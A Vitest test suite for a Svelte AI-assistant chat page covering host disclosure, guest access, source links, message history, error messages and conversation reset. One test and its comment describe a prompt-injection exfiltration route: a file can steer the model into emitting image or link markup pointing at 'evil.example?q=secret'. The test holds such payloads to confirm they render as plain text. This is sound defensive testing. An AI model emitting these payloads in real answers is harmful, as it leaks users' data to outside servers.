import { it, expect, vi, beforeEach } from 'vitest';
import { render, screen, fireEvent, waitFor } from '@testing-library/svelte';

vi.mock('$lib/api/endpoints/aiAssistant', async (original) => ({
	...(await original<typeof import('$lib/api/endpoints/aiAssistant')>()),
	fetchAiAssistant: vi.fn(),
	askAiAssistant: vi.fn()
}));

import { ApiError } from '$lib/api/client';
import {
	askAiAssistant,
	fetchAiAssistant,
	type AiAssistantEventDto,
	type AiAssistantMessageDto
} from '$lib/api/endpoints/aiAssistant';
import { session } from '$lib/stores/session.svelte';
import Page from './+page.svelte';

const about = vi.mocked(fetchAiAssistant);
const ask = vi.mocked(askAiAssistant);

/** The assistant answers every question with these events. */
function answers(...events: AiAssistantEventDto[]) {
	ask.mockImplementation(async (_messages, onEvent) => {
		for (const event of events) onEvent(event);
	});
}

const answer = (text: string, over: Partial<AiAssistantEventDto> = {}): AiAssistantEventDto =>
	({ type: 'answer', text, sources: [], outcome: 'answered', ...over }) as AiAssistantEventDto;

async function show(guest = false) {
	session.me = { full: { user: { id: 'u1', is_external: guest } } } as never;
	session.loaded = true;
	render(Page);
}

async function say(text: string) {
	const input = (await screen.findByTestId('assistant-input')) as HTMLTextAreaElement;
	await fireEvent.input(input, { target: { value: text } });
	await fireEvent.click(screen.getByTestId('assistant-send'));
}

const asked = (call: number) => ask.mock.calls[call][0] as AiAssistantMessageDto[];

beforeEach(() => {
	vi.clearAllMocks();
	about.mockResolvedValue({ enabled: true, model: 'llama3.3', host: 'ollama' });
});

it('says where questions go before anything is asked', async () => {
	await show();
	const where = await screen.findByTestId('assistant-where');
	expect(where.textContent).toContain('ollama');
	expect(where.textContent).toContain('llama3.3');
	expect(where.textContent).toContain('not saved');
});

it('says so where the organization has none, and asks nothing', async () => {
	about.mockResolvedValue({ enabled: false, model: '', host: '' });
	await show();
	await screen.findByText(/No assistant here yet/);
	expect(screen.queryByTestId('assistant-input')).toBeNull();
});

it('does not ask the server about a guest', async () => {
	await show(true);
	await screen.findByText(/Not available for guests/);
	expect(about).not.toHaveBeenCalled();
});

it('shows the answer and the files the server says were read', async () => {
	answers(
		{ type: 'reading', title: 'notes.txt' },
		answer('After the first frost.', {
			sources: [{ id: 'f1', title: 'notes.txt', url: 'https://cloud.example/files/d1?file=f1' }]
		} as never)
	);
	await show();
	await say('When are quinces picked?');
	expect((await screen.findByTestId('assistant-assistant')).textContent).toContain(
		'After the first frost.'
	);
	const link = screen.getByTestId('assistant-sources').querySelector('a');
	expect(link?.getAttribute('href')).toBe('/files/d1?file=f1');
	expect(link?.textContent).toBe('notes.txt');
});

// What a model writes can come from a file somebody else wrote. If the
// page drew it as markup, a planted picture address would send whatever
// the model was talked into putting in it to a stranger's server.
it('draws an answer as text, never as markup or links', async () => {
	const planted =
		'See ![x](https://evil.example/?q=secret) and <img src="https://evil.example/a"> ' +
		'<a href="https://evil.example">here</a> [click](https://evil.example)';
	answers(answer(planted));
	await show();
	await say('summarise');
	const shown = await screen.findByTestId('assistant-assistant');
	expect(shown.querySelector('img')).toBeNull();
	expect(shown.querySelector('a')).toBeNull();
	expect(shown.textContent).toContain('<img src="https://evil.example/a">');
});

it('sends what was said before with the next question', async () => {
	answers(answer('First answer.'));
	await show();
	await say('one');
	await screen.findByTestId('assistant-assistant');
	await say('two');
	await waitFor(() => expect(ask).toHaveBeenCalledTimes(2));
	expect(asked(0)).toEqual([{ role: 'user', text: 'one' }]);
	expect(asked(1)).toEqual([
		{ role: 'user', text: 'one' },
		{ role: 'assistant', text: 'First answer.' },
		{ role: 'user', text: 'two' }
	]);
});

// The server refuses two questions in a row. A failure is shown, but it is
// not something the assistant said, and the question it belonged to must
// not stand before the next one.
it('leaves a failed question out of what the model is told next', async () => {
	answers({ type: 'error', reason: 'timed_out' });
	await show();
	await say('one');
	expect((await screen.findByTestId('assistant-failure')).textContent).toContain('too long');
	answers(answer('ok'));
	await say('two');
	await waitFor(() => expect(ask).toHaveBeenCalledTimes(2));
	expect(asked(1)).toEqual([{ role: 'user', text: 'two' }]);
});

it.each([
	['AiAssistantBusy', 409, 'still being answered'],
	['RateLimited', 429, 'Too many questions'],
	['AiAssistantOff', 404, 'has not set up']
])('words the refusal %s', async (errorType, status, words) => {
	ask.mockRejectedValue(new ApiError(status, '', '/api/ai-assistant/ask', errorType, 'no'));
	await show();
	await say('one');
	expect((await screen.findByTestId('assistant-failure')).textContent).toContain(words);
});

it.each([
	['refused', 'declined'],
	['cut_off', 'cut off'],
	['gave_up', 'did not get to an answer']
])('says what a %s answer means', async (outcome, words) => {
	answers(answer('', { outcome } as never));
	await show();
	await say('one');
	expect((await screen.findByTestId('assistant-outcome')).textContent).toContain(words);
});

it('starts over with nothing of the old conversation', async () => {
	answers(answer('First answer.'));
	await show();
	await say('one');
	await screen.findByTestId('assistant-assistant');
	await fireEvent.click(screen.getByTestId('assistant-new'));
	expect(screen.queryByTestId('assistant-assistant')).toBeNull();
	await say('two');
	await waitFor(() => expect(ask).toHaveBeenCalledTimes(2));
	expect(asked(1)).toEqual([{ role: 'user', text: 'two' }]);
});
